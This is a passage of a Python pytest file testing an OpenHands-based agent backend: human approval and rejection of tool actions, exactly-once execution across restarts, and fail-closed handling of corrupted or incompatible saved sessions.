        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )
    with backend._run_lock:
        backend._execution_active = True

    try:
        events = backend.reconcile(
            session_id="session-1",
            known_source_event_ids=frozenset(),
        )
        lifecycle_events = [event for event in events if isinstance(event, BackendLifecycleEvent)]

        assert lifecycle_events
        assert lifecycle_events[-1].lifecycle == BackendLifecycle.RUNNING
        assert not any(isinstance(event, BackendErrorEvent) for event in events)
    finally:
        with backend._run_lock:
            backend._execution_active = False
        backend.close()


def test_real_sdk_task_tracker_updates_the_shared_task_plan(tmp_path: Path) -> None:
    llm = TestLLM.from_messages(
        [
            Message(
                role="assistant",
                content=[TextContent(text="")],
                tool_calls=[
                    MessageToolCall(
                        id="task-plan-call",
                        name=TaskTrackerTool.name,
                        arguments=json.dumps(
                            {
                                "command": "plan",
                                "task_list": [
                                    {
                                        "title": "Inspect synthetic inputs",
                                        "notes": "Private implementation detail",
                                        "status": "done",
                                    },
                                    {
                                        "title": "Verify the analysis",
                                        "status": "in_progress",
                                    },
                                ],
                            }
                        ),
                        origin="completion",
                    )
                ],
            ),
            _assistant_message("The task plan is ready."),
        ]
    )
    backend = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            llm,
            tools=[Tool(name=TaskTrackerTool.name)],
        ),
    )
    backend.submit_turn(session_id="session-1", prompt="Plan the synthetic analysis")
    group = _wait_for_pending_group(backend)
    backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )

    events = _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
    task_plan = next(event for event in events if isinstance(event, BackendTaskPlanEvent))

    assert [(task.title, task.status) for task in task_plan.tasks] == [
        ("Inspect synthetic inputs", BackendTaskStatus.DONE),
        ("Verify the analysis", BackendTaskStatus.IN_PROGRESS),
    ]
    assert "Private implementation detail" not in repr(task_plan)
    assert llm.call_count == 2
    backend.close()


def test_restart_reconciliation_does_not_repeat_the_model_call(tmp_path: Path) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages([_assistant_message("Persisted result.")])
    first = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            first_llm,
            tools=[],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first.submit_turn(session_id="session-1", prompt="Run once")
    first_events = _wait_for_lifecycle(first, BackendLifecycle.FINISHED)
    first.close()

    restored_llm = TestLLM.from_messages([])
    restored = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            restored_llm,
            tools=[],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    restored_events = restored.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert restored_llm.call_count == 0
    assert [event.source_event_id for event in restored_events] == [
        event.source_event_id for event in first_events
    ]
    restored.close()


def test_legacy_action_binding_reports_one_incompatibility_without_opening_a_worker(
    tmp_path: Path,
) -> None:
    def unexpected_conversation(
        _event_callback: object, _token_callback: object
    ) -> BaseConversation:
        pytest.fail("Legacy approval identity must be refused before opening the worker")

    backend = _backend(tmp_path, unexpected_conversation)
    try:
        known = frozenset({"openhands:legacy-action:proposal"})
        (diagnostic,) = backend.reconcile(session_id="session-1", known_source_event_ids=known)
        assert isinstance(diagnostic, BackendErrorEvent)
        assert diagnostic.error_code == BackendErrorCode.SESSION_RUNTIME_INCOMPATIBLE
        assert diagnostic.source_event_id is not None
        assert (
            backend.reconcile(
                session_id="session-1", known_source_event_ids=known | {diagnostic.source_event_id}
            )
            == ()
        )
    finally:
        backend.close()


def test_corrupted_openhands_event_store_fails_closed_without_model_work(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages([_assistant_message("Persisted result.")])
    first = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            first_llm,
            tools=[],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first.submit_turn(session_id="session-1", prompt="Persist one result")
    _wait_for_lifecycle(first, BackendLifecycle.FINISHED)
    first.close()

    event_file = sorted(persistence_dir.rglob("event-*.json"))[0]
    event_file.write_text("{", encoding="utf-8")
    restored_llm = TestLLM.from_messages([])
    restored = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            restored_llm,
            tools=[],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )

    reconciled = restored.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )
    submitted = restored.submit_turn(session_id="session-1", prompt="Do not continue")

    assert event_file.read_text(encoding="utf-8") == "{"
    assert restored_llm.call_count == 0
    assert any(
        isinstance(event, BackendErrorEvent) and event.error_code == BackendErrorCode.WORKER_STOPPED
        for event in (*reconciled, *submitted)
    )
    assert str(event_file) not in repr((*reconciled, *submitted))
    restored.close()


def test_published_sdk_session_is_rejected_without_model_calls_or_state_rewrites(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.UUID("00000000-0000-4000-8000-000000000141")
    persistence_dir = tmp_path / "openhands"
    state_root = Path(LocalConversation.get_persistence_dir(persistence_dir, conversation_id))
    fixture = Path(__file__).parent / "fixtures" / "openhands-1.41.0-pending.json"
    records = json.loads(fixture.read_text(encoding="utf-8"))
    for relative, payload in records.items():
        path = state_root / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(payload), encoding="utf-8")
    before = {path: path.read_bytes() for path in state_root.rglob("*.json")}
    llm = TestLLM.from_messages([])
    backend = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )

    events = backend.submit_turn(session_id="session-1", prompt="Continue the saved task")

    assert llm.call_count == 0
    assert not (tmp_path / "workspace" / "result.txt").exists()
    assert {path: path.read_bytes() for path in state_root.rglob("*.json")} == before
    assert any(
        isinstance(event, BackendErrorEvent)
        and event.error_code == BackendErrorCode.SESSION_RUNTIME_INCOMPATIBLE
        for event in events
    )
    backend.close()


def test_pending_action_restart_recovers_without_duplicate_model_or_tool_work(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages(
        [_tool_message(("call-restart", "printf restored > restored.txt"))]
    )
    first = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            first_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first.submit_turn(session_id="session-1", prompt="Create one synthetic file")
    original_group = _wait_for_pending_group(first)

    assert first_llm.call_count == 1
    assert not (tmp_path / "workspace" / "restored.txt").exists()
    first.close()

    restored_llm = _StrictToolHistoryTestLLM.from_messages(
        [_assistant_message("The file was created once.")]
    )
    restored = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            restored_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    restored_group = restored.pending_action_group(session_id="session-1")

    assert restored_group == original_group
    assert restored_llm.call_count == 0
    restored.resolve_confirmation(
        session_id="session-1",
        action_group_id=original_group.group_id,
        approved=True,
    )
    _wait_for_lifecycle(restored, BackendLifecycle.FINISHED)

    assert (tmp_path / "workspace" / "restored.txt").read_text(encoding="utf-8") == "restored"
    assert restored_llm.call_count == 1
    assert restored.pending_action_group(session_id="session-1") is None
    restored.close()


def test_grouped_pending_actions_restart_with_matched_tool_history(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages(
        [
            _tool_message(
                ("call-restart-first", "printf first > first.txt"),
                ("call-restart-second", "printf second > second.txt"),
            )
        ]
    )
    first = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            first_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first.submit_turn(session_id="session-1", prompt="Create two synthetic files")
    original_group = _wait_for_pending_group(first)
    first.close()

    restored_llm = _StrictToolHistoryTestLLM.from_messages(
        [_assistant_message("Both files were created once.")]
    )
    restored = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            restored_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    restored_group = restored.pending_action_group(session_id="session-1")

    assert restored_group == original_group
    restored.resolve_confirmation(
        session_id="session-1",
        action_group_id=original_group.group_id,
        approved=True,
    )
    _wait_for_lifecycle(restored, BackendLifecycle.FINISHED)

    assert (tmp_path / "workspace" / "first.txt").read_text(encoding="utf-8") == "first"
    assert (tmp_path / "workspace" / "second.txt").read_text(encoding="utf-8") == "second"
    assert restored_llm.call_count == 1
    restored.close()


class _ProcessStopped(BaseException):
    """Stands in for the gateway process stopping where it is raised."""


def _restartable_sdk_service(
    tmp_path: Path, state_root: Path, llm: TestLLM, conversation_id: uuid.UUID
) -> SessionService:
    """Build a local-launch session whose journal and conversation state live under one root."""
    persistence_dir = state_root / "openhands"
    backend = OpenHandsSdkBackend(
        profile=_local_profile(),
        workspace=tmp_path / "workspace",
        persistence_dir=persistence_dir,
        conversation_key="backend-test",
        env={},
        conversation_factory=_conversation_factory(
            tmp_path,
            llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    return SessionService.local_default(
        state_root / "sessions",
        session_id="session-1",
        backend=backend,
        env={},
        clock=lambda: "2026-07-25T00:00:00Z",
    )


def _session_command(command_id: str, kind: CommandKind, **payload: JsonValue) -> SessionCommand:
    return SessionCommand(
        command_id=command_id,
        session_id="session-1",
        kind=kind,
        actor_id="test-user",
        created_at="2026-07-25T00:00:00Z",
        payload=payload,
    )


def _journaled_pending_group(service: SessionService) -> PendingActionGroup:
    backend = cast(OpenHandsSdkBackend, service.backend)
    service.handle(_session_command("chat", CommandKind.CHAT, prompt="Count once"))
    group = _wait_for_pending_group(backend)
    # The run that requested confirmation journals the proposal when its final publication
    # returns; an approval before that is refused as not yet durably published.
    assert backend.wait_for_idle(60)
    service.reconcile()
    assert any(
        event.kind == EventKind.CONFIRMATION_REQUESTED
        and cast(dict[str, JsonValue], event.payload["request"])["group_id"] == group.group_id
        for event in service.replay_events()
    )
    return group


def _copy_state_during_step(
    service: SessionService, workspace: Path, live: Path, stopped: Path
) -> None:
    """Copy the state a process stop leaves behind, then let the held approved step finish."""
    try:
        deadline = time.monotonic() + 60
        while not (workspace / "count.txt").exists():
            if time.monotonic() > deadline:
                pytest.fail("The approved step did not start")
            time.sleep(0.02)
        # Journal writes hold the command lock, so the copy contains only complete records.
        with service._command_lock:
            shutil.copytree(live, stopped)
    finally:
        (workspace / "release.txt").touch()


@pytest.mark.parametrize("approval_journaled", [True, False])
def test_a_stop_during_an_approved_step_never_runs_the_set_again(
    tmp_path: Path, approval_journaled: bool
) -> None:
    # On restart the SDK reports the in-flight action as interrupted.
    conversation_id = uuid.uuid4()
    live, stopped = tmp_path / "live", tmp_path / "stopped"
    workspace = tmp_path / "workspace"
    counter = workspace / "count.txt"
    service = _restartable_sdk_service(
        tmp_path,
        live,
        TestLLM.from_messages(
            [
                # The step stays running until the stopped state has been copied.
                _tool_message(
                    (
                        "call-count",
                        "printf x >> count.txt; until [ -e release.txt ]; do sleep 0.05; done",
                    )
                ),
                _assistant_message("Counted once."),
            ]
        ),
        conversation_id,
    )
    backend = cast(OpenHandsSdkBackend, service.backend)
    group = _journaled_pending_group(service)
    approve = _session_command(
        "approve", CommandKind.APPROVE, target_type="action-set", target_id=group.group_id
    )
    if approval_journaled:
        service.handle(approve)
        _copy_state_during_step(service, workspace, live, stopped)
    else:
        # The stop falls between handing the approval to OpenHands and journaling its result.
        original = backend.resolve_confirmation

        def stop_after_dispatch(
            *,
            session_id: str,
            action_group_id: str,
            approved: bool,
            reason: str | None = None,  # noqa: ARG001
        ) -> tuple[BackendEvent, ...]:
            original(session_id=session_id, action_group_id=action_group_id, approved=approved)
            _copy_state_during_step(service, workspace, live, stopped)
            raise _ProcessStopped

        backend.resolve_confirmation = stop_after_dispatch  # type: ignore[method-assign]
        with pytest.raises(_ProcessStopped):
            service.handle(approve)
    assert backend.wait_for_idle(60)
    _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
    service.close()

    restored = _restartable_sdk_service(
        tmp_path,
        stopped,
        TestLLM.from_messages([_assistant_message("Counted again.")]),
        conversation_id,
    )
    try:
        restored.reconcile()
        restored.reconcile()
        assert restored.backend.pending_action_group(session_id="session-1") is None
        refused = [
            restored.handle(
                _session_command(
                    command_id, kind, target_type="action-set", target_id=group.group_id
                )
            )
            for kind, command_id in (
                (CommandKind.APPROVE, "approve-again"),
                (CommandKind.DENY, "reject-after-run"),
            )
        ]
        # A second run would have appended before its worker exits.
        assert cast(OpenHandsSdkBackend, restored.backend).wait_for_idle(60)
        assert counter.read_text(encoding="utf-8") == "x"
        assert all(result.events[-1].kind == EventKind.ERROR_RECORDED for result in refused)
        assert not restored.store.unresolved_command_ids()
        events = restored.replay_events()
        unknown = [
            event
            for event in events
            if event.payload.get("code") == BackendErrorCode.ACTION_OUTCOME_UNKNOWN.value
        ]
        assert len(unknown) == 1
        assert unknown[0].payload["group_id"] == group.group_id
        assert unknown[0].payload["command_id"] == approve.command_id
        assert unknown[0].payload["tool_call_id"] == group.actions[0].tool_call_id
        assert "tool_call_ids" not in unknown[0].payload
        assert [
            event.payload["decision"]
            for event in events
            if event.kind == EventKind.APPROVAL_RECORDED
        ] == ["approved"]
        projection = project_session(events, session_id="session-1")
        assert projection.lifecycle.status == "error"
        assert projection.available_commands == ()
        assert projection.pending_approval is None
        assert [action.state for action in projection.actions] == ["outcome-unknown"]
        restored.audit_log.verify()
    finally:
        restored.close()


def test_rejected_pending_action_restart_rebuilds_history_before_next_turn(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages(
        [_tool_message(("call-restart-reject", "printf denied > denied.txt"))]
    )
    first = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            first_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first.submit_turn(session_id="session-1", prompt="Create a file")
    original_group = _wait_for_pending_group(first)
    first.close()

    restored_llm = _StrictToolHistoryTestLLM.from_messages(
        [_assistant_message("The rejected action was not executed.")]
    )
    restored = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            restored_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    rejected = restored.resolve_confirmation(
        session_id="session-1",
        action_group_id=original_group.group_id,
        approved=False,
    )

    assert any(
        isinstance(event, BackendConfirmationResolutionEvent) and not event.approved
        for event in rejected
    )
    restored.submit_turn(session_id="session-1", prompt="Continue without creating the file")
    _wait_for_lifecycle(restored, BackendLifecycle.FINISHED)

    assert not (tmp_path / "workspace" / "denied.txt").exists()
    assert restored_llm.call_count == 1
    restored.close()


def test_gateway_interface_handoff_preserves_real_sdk_session_exactly_once(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.uuid4()
    first_llm = TestLLM.from_messages(
        [_tool_message(("call-gateway-handoff", "printf handoff > handoff.txt"))]
    )
    browser_gateway = _openhands_gateway(
        tmp_path,
        first_llm,
        conversation_id=conversation_id,
    )
    chat = SessionCommand(
        command_id="browser-chat",
        session_id="session-1",
        kind=CommandKind.CHAT,
        actor_id="test-user",
        created_at="2026-07-25T00:00:00Z",
        payload={"prompt": "Create one synthetic handoff file"},
    )
    browser_gateway.handle(chat)
    browser_projection = _wait_for_gateway_pending_approval(browser_gateway)
    pending = browser_projection.pending_approval
    assert pending is not None

    restored_llm = _StrictToolHistoryTestLLM.from_messages(
        [_assistant_message("The handoff file was created once.")]
    )
    cli_gateway = _openhands_gateway(
        tmp_path,
        restored_llm,
        conversation_id=conversation_id,
    )
    approve = SessionCommand(
        command_id="cli-approve",
        session_id="session-1",
        kind=CommandKind.APPROVE,
        actor_id="test-user",
        created_at="2026-07-25T00:00:01Z",
        payload={"target_type": "action-set", "target_id": pending.group_id},
    )

    with pytest.raises(SessionOwnershipError, match="active in another Heartwood process"):
        cli_gateway.handle(approve)

    browser_gateway.stop()
    first_approval = cli_gateway.handle(approve)
    _wait_for_gateway_lifecycle(cli_gateway, "finished")
    retried_approval = cli_gateway.handle(approve)

    assert retried_approval.events == first_approval.events
    assert first_approval.replayed is False
    assert retried_approval.replayed is True
    assert first_llm.call_count == 1
    assert restored_llm.call_count == 1
    assert (tmp_path / "handoff.txt").read_text(encoding="utf-8") == "handoff"

    audit_command = SessionCommand(
        command_id="cli-audit",
        session_id="session-1",
        kind=CommandKind.AUDIT_EXPORT,
        actor_id="test-user",
        created_at="2026-07-25T00:00:02Z",
    )
    cli_gateway.handle(audit_command)
    replayed = cli_gateway.replay_events(session_id="session-1")
    repeated_replay = cli_gateway.replay_events(session_id="session-1")
    audit = cli_gateway.audit_export("session-1")
    repeated_audit = cli_gateway.audit_export("session-1")
    cli_projection = cli_gateway.session_projection(session_id="session-1")
    reader_llm = TestLLM.from_messages([])
    browser_reader = _openhands_gateway(tmp_path, reader_llm, conversation_id=conversation_id)
    try:
        browser_persisted_projection = browser_reader.persisted_session_projection(
            session_id="session-1"
        )
        assert reader_llm.call_count == 0
    finally:
        browser_reader.stop()

    assert replayed == repeated_replay
    assert [event.sequence for event in replayed] == list(range(len(replayed)))
    assert audit["content"] == repeated_audit["content"]
    assert _durable_projection(cli_projection) == _durable_projection(browser_persisted_projection)
    cli_gateway.stop()


def test_completed_tool_turn_restarts_without_repeating_model_or_tool_work(
    tmp_path: Path,
) -> None:
    conversation_id = uuid.uuid4()
    persistence_dir = tmp_path / "openhands"
    first_llm = TestLLM.from_messages(
        [
            _tool_message(("call-once", "printf once > once.txt")),
            _assistant_message("The file was created."),
        ]
    )
    first = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            first_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    first.submit_turn(session_id="session-1", prompt="Create one file")
    group = _wait_for_pending_group(first)
    first.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )
    original_events = _wait_for_lifecycle(first, BackendLifecycle.FINISHED)
    first.close()

    restored_llm = TestLLM.from_messages([])
    restored = _backend(
        tmp_path,
        _conversation_factory(
            tmp_path,
            restored_llm,
            tools=[Tool(name=TerminalTool.name)],
            conversation_id=conversation_id,
            persistence_dir=persistence_dir,
        ),
    )
    restored_events = restored.reconcile(
        session_id="session-1",
        known_source_event_ids=frozenset(),
    )

    assert (tmp_path / "workspace" / "once.txt").read_text(encoding="utf-8") == "once"
    assert restored_llm.call_count == 0
    assert restored.pending_action_group(session_id="session-1") is None
    assert [event.source_event_id for event in restored_events] == [
        event.source_event_id for event in original_events
    ]
    restored.close()


def test_real_sdk_grouped_approval_executes_every_action_once(tmp_path: Path) -> None:
    llm = TestLLM.from_messages(
        [
            _tool_message(
                ("call-1", "printf first > first.txt"),
                ("call-2", "printf second > second.txt"),
            ),
            _assistant_message("Both files were created."),
        ]
    )
    backend = _backend(
        tmp_path,
        _conversation_factory(tmp_path, llm, tools=[Tool(name=TerminalTool.name)]),
    )
    backend.submit_turn(session_id="session-1", prompt="Create two synthetic files")
    group = _wait_for_pending_group(backend)

    resolved = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=True,
    )

    assert [event.kind for event in resolved] == [
        BackendEventKind.CONFIRMATION_RESOLVED,
        BackendEventKind.CONFIRMATION_RESOLVED,
        BackendEventKind.LIFECYCLE,
    ]
    assert isinstance(resolved[-1], BackendLifecycleEvent)
    assert resolved[-1].lifecycle == BackendLifecycle.RUNNING
    _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
    assert (tmp_path / "workspace" / "first.txt").read_text(encoding="utf-8") == "first"
    assert (tmp_path / "workspace" / "second.txt").read_text(encoding="utf-8") == "second"
    assert llm.call_count == 2
    backend.close()


@pytest.mark.parametrize("reopen", [False, True])
def test_real_sdk_reused_model_tool_id_keeps_approvals_and_results_separate(
    tmp_path: Path,
    reopen: bool,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    llm = TestLLM.from_messages(
        [
            _tool_message(("toolu_01", "printf first")),
            _tool_message(("toolu_01", "printf second")),
            _assistant_message("Completed both actions."),
        ]
    )
    conversation_id = uuid.uuid4()
    tools = [Tool(name=TerminalTool.name)]
    backend = _backend(
        tmp_path,
        _conversation_factory(tmp_path, llm, tools=tools, conversation_id=conversation_id),
    )
    try:
        backend.submit_turn(session_id="session-1", prompt="Run both synthetic commands")
        first = _wait_for_pending_group(backend)
        backend.resolve_confirmation(
            session_id="session-1", action_group_id=first.group_id, approved=True
        )
        assert backend.wait_for_idle(10)
        second = _wait_for_pending_group(backend)
        assert first.group_id != second.group_id
        assert first.actions[0].tool_call_id != second.actions[0].tool_call_id
        second_result = backend.resolve_confirmation(
            session_id="session-1", action_group_id=second.group_id, approved=True
        )
        assert isinstance(second_result[0], BackendConfirmationResolutionEvent)
        events = _wait_for_lifecycle(backend, BackendLifecycle.FINISHED)
        actions = (first.actions[0], second.actions[0])
        assert all(action.tool_call_id == action.action_id for action in actions)
        executions = [
            event.tool_execution for event in events if isinstance(event, BackendToolExecutionEvent)
        ]
        assert [execution.tool_call_id for execution in executions] == [
            action.tool_call_id for action in actions
        ]
    finally:
        backend.close()

    if reopen:
        offline = TestLLM.from_messages([_assistant_message("Both results are still visible.")])
        requests: list[list[Message]] = []
        original_completion = TestLLM.completion

        def capture_completion(
            llm: TestLLM,
            messages: list[Message],
            tools: Sequence[ToolDefinition[Action, Observation]] | None = None,
            add_security_risk_prediction: bool = False,
            on_token: TokenCallbackType | None = None,
            call_context: LLMCallContext | None = None,
            **kwargs: object,
        ) -> LLMResponse:
            requests.append(messages)
            return original_completion(
                llm, messages, tools, add_security_risk_prediction, on_token, call_context, **kwargs
            )

        monkeypatch.setattr(TestLLM, "completion", capture_completion)
        restored = _backend(
            tmp_path,
            _conversation_factory(tmp_path, offline, tools=tools, conversation_id=conversation_id),
        )
        try:
            conversation = cast(LocalConversation, restored._get_conversation())
            observations = [
                (event.action_id, event.tool_call_id, event.observation.text)
                for event in conversation.state.view.events
                if isinstance(event, ObservationEvent) and event.tool_call_id == "toolu_01"
            ]
            assert [action_id for action_id, _, _ in observations] == [
                actions[0].action_id,
                actions[1].action_id,
            ]
            assert "first" in observations[0][2]
            assert "second" in observations[1][2]
            assert offline.call_count == 0
            restored.submit_turn(session_id="session-1", prompt="Recall both results.")
            _wait_for_lifecycle(restored, BackendLifecycle.FINISHED)
            assert offline.call_count == len(requests) == 1
            results = [
                "".join(content_to_str(message.content))
                for message in requests[0]
                if message.role == "tool" and message.tool_call_id == "toolu_01"
            ]
            assert len(results) == 2
            assert "first" in results[0]
            assert "second" in results[1]
        finally:
            restored.close()


def test_real_sdk_grouped_rejection_executes_nothing_and_does_not_continue(
    tmp_path: Path,
) -> None:
    llm = TestLLM.from_messages(
        [
            _tool_message(("call-1", "printf rejected > rejected.txt")),
            _assistant_message("This response must not be consumed."),
        ]
    )
    backend = _backend(
        tmp_path,
        _conversation_factory(tmp_path, llm, tools=[Tool(name=TerminalTool.name)]),
    )
    backend.submit_turn(session_id="session-1", prompt="Create a file")
    group = _wait_for_pending_group(backend)

    resolved = backend.resolve_confirmation(
        session_id="session-1",
        action_group_id=group.group_id,
        approved=False,
    )

    assert [event.kind for event in resolved[:1]] == [BackendEventKind.CONFIRMATION_RESOLVED]
    assert not (tmp_path / "workspace" / "rejected.txt").exists()
    assert llm.call_count == 1
    assert backend.pending_action_group(session_id="session-1") is None
    backend.close()


def test_active_run_can_be_steered_paused_and_resumed(tmp_path: Path) -> None:
    conversation = _ControlledConversation()
    backend = _backend(
        tmp_path,
        cast(
            ConversationFactory,
            lambda _event_callback, _token_callback: conversation,
        ),
    )

    submitted = Event()

    def submit() -> None:
        backend.submit_turn(session_id="session-1", prompt="Start")
        submitted.set()

    submitter = Thread(target=submit, daemon=True)
    submitter.start()
    assert submitted.wait(timeout=2)
    submitter.join(timeout=2)
    assert not submitter.is_alive()
    assert conversation.started.wait(timeout=2)
    run_thread = backend._run_thread
    backend._start_run(
        session_id="session-1",
        conversation=cast(BaseConversation, conversation),
    )
    assert backend._run_thread is run_thread

    active_state = _BranchState(conversation.id)
    active_state.execution_status = ConversationExecutionStatus.RUNNING
    action = _terminal_action_event("active-action", "active-call", "printf safe")
    active_state.events = (action,)
    conversation.state = active_state
    assert backend.pending_action_group(session_id="session-1") is None
    assert backend.submit_turn(session_id="session-1", prompt="Steer") == ()
    active_state.events = (
        action,
        ObservationEvent(
            action_id=action.id,
            tool_name=action.tool_name,
            tool_call_id=action.tool_call_id,
            observation=TerminalObservation(command="printf safe", exit_code=0),
        ),
    )
    paused_directly = backend.pause(session_id="session-1")
    assert conversation.stopped.wait(timeout=2)
    paused = (
        *paused_directly,
        *backend.reconcile(
            session_id="session-1",
            known_source_event_ids=frozenset(),
        ),
    )

    assert conversation.messages == [("Start", "heartwood-user"), ("Steer", "heartwood-user")]
    assert any(
        isinstance(event, BackendLifecycleEvent) and event.lifecycle == BackendLifecycle.PAUSED
        for event in paused
    )
    resumed = backend.resume(session_id="session-1")
    assert isinstance(resumed[0], BackendLifecycleEvent)
    assert resumed[0].lifecycle == BackendLifecycle.RUNNING
    backend.close()


@pytest.mark.parametrize("sender", ["heartwood-user", "outside-result"])
@pytest.mark.parametrize(
    ("stopped_status", "error"),
    [
        (ConversationExecutionStatus.PAUSED, BackendErrorCode.ACTION_OUTCOME_UNKNOWN),
        (ConversationExecutionStatus.WAITING_FOR_CONFIRMATION, BackendErrorCode.INVALID_STATE),
    ],
)
def test_submit_rechecks_state_when_run_stops_during_send_message(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    sender: str,
    stopped_status: ConversationExecutionStatus,
    error: BackendErrorCode,
) -> None:
    conversation = _ControlledConversation()
    state = _BranchState(conversation.id)
    conversation.state = state
    backend = _backend(
        tmp_path,
        cast(ConversationFactory, lambda _event_callback, _token_callback: conversation),
    )
    run = conversation.arun
    send = conversation.send_message
    publishing, release = Event(), Event()
    runs = 0

    async def stop_with_action() -> None:
        nonlocal runs
        runs += 1
        await run()
        state.events = (_terminal_action_event("stopped-action", "stopped-call", "true"),)
        state.execution_status = stopped_status

    def publish(events: tuple[BackendEvent, ...]) -> None:
        if isinstance(events[-1], BackendExecutionSettledEvent):
            publishing.set()
            assert release.wait(5)

    def send_at_stop(message: str, sender: str | None = None) -> None:
        conversation.release.set()
        assert publishing.wait(5)
        send(message, sender)
        state.events = (
            *state.events,
            MessageEvent(
                source="user",
                sender=sender,
                llm_message=Message(role="user", content=[TextContent(text=message)]),
            ),
        )

    monkeypatch.setattr(conversation, "arun", stop_with_action)
    backend.bind_runtime(event_sink=publish, token_sink=lambda _: None)
    try:
        backend.submit_turn(session_id="session-1", prompt="Start")
        assert conversation.started.wait(5)
        monkeypatch.setattr(conversation, "send_message", send_at_stop)
        if sender == "outside-result":
            events = backend.submit_context(session_id="session-1", content="Follow up")
        else:
            events = backend.submit_turn(session_id="session-1", prompt="Follow up")
        assert events == (BackendErrorEvent(error_code=error),)
        release.set()
        assert backend.wait_for_idle(5)
        assert runs == 1
    finally:
        release.set()
        conversation.release.set()
        backend.close()


@pytest.mark.parametrize(
    "native_status",
    [BackendLifecycle.RUNNING, BackendLifecycle.FINISHED],
    ids=["running", "finished"],
)
def test_deferred_progress_announces_running_on_the_first_successful_batch(
    tmp_path: Path, native_status: BackendLifecycle
) -> None:
    backend = _backend(
        tmp_path, _conversation_factory(tmp_path, TestLLM.from_messages([]), tools=[])
    )
    service = SessionService.local_default(
        tmp_path / "sessions", session_id="session-1", backend=backend, env={}
    )
    publisher = backend._event_sink
    assert isinstance(publisher, BackendEventPublisher)
    progress = BackendAgentMessageEvent(message="Progress", source_event_id="message")
    native = BackendLifecycleEvent(lifecycle=native_status, source_event_id="native-lifecycle")
    offers: list[tuple[BackendEvent, ...]] = []

    def offer(batch: tuple[BackendEvent, ...]) -> bool:
        offers.append(batch)
        return len(offers) > 1 and publisher.try_publish_progress(batch)

    backend.bind_runtime(
        event_sink=BackendEventPublisher(publisher, offer), token_sink=lambda _: None
    )
    backend._announce_running = True
    try:
        assert backend._publish_progress((progress,)) == ()
        assert backend._publish_progress((progress, native)) == ("message", "native-lifecycle")
        if native_status == BackendLifecycle.RUNNING:
            message, running = offers[1]
            assert message == progress
            assert isinstance(running, BackendLifecycleEvent)
            assert running.source_event_id == native.source_event_id
            assert running.deferred_start_source_event_id is not None
            expected_sources = [native.source_event_id]
        else:
            started, *published = offers[1]
            assert isinstance(started, BackendLifecycleEvent)
            assert started.lifecycle == BackendLifecycle.RUNNING
            assert started.source_event_id != native.source_event_id
            assert published == [progress, native]
            expected_sources = [started.source_event_id, native.source_event_id]
        assert backend._publish_progress((native,)) == ("native-lifecycle",)
        assert offers[2] == (native,)
        assert [
            event.payload["source_event_id"]
            for event in service.replay_events()
            if event.kind == EventKind.AGENT_LIFECYCLE_UPDATED
        ] == expected_sources
    finally:
        service.close()


@pytest.mark.parametrize("interval", ["native_return", "final_publication"])
@pytest.mark.parametrize("sender", ["heartwood-user", "outside-result"])
def test_settled_worker_hands_off_only_after_its_session_publication(
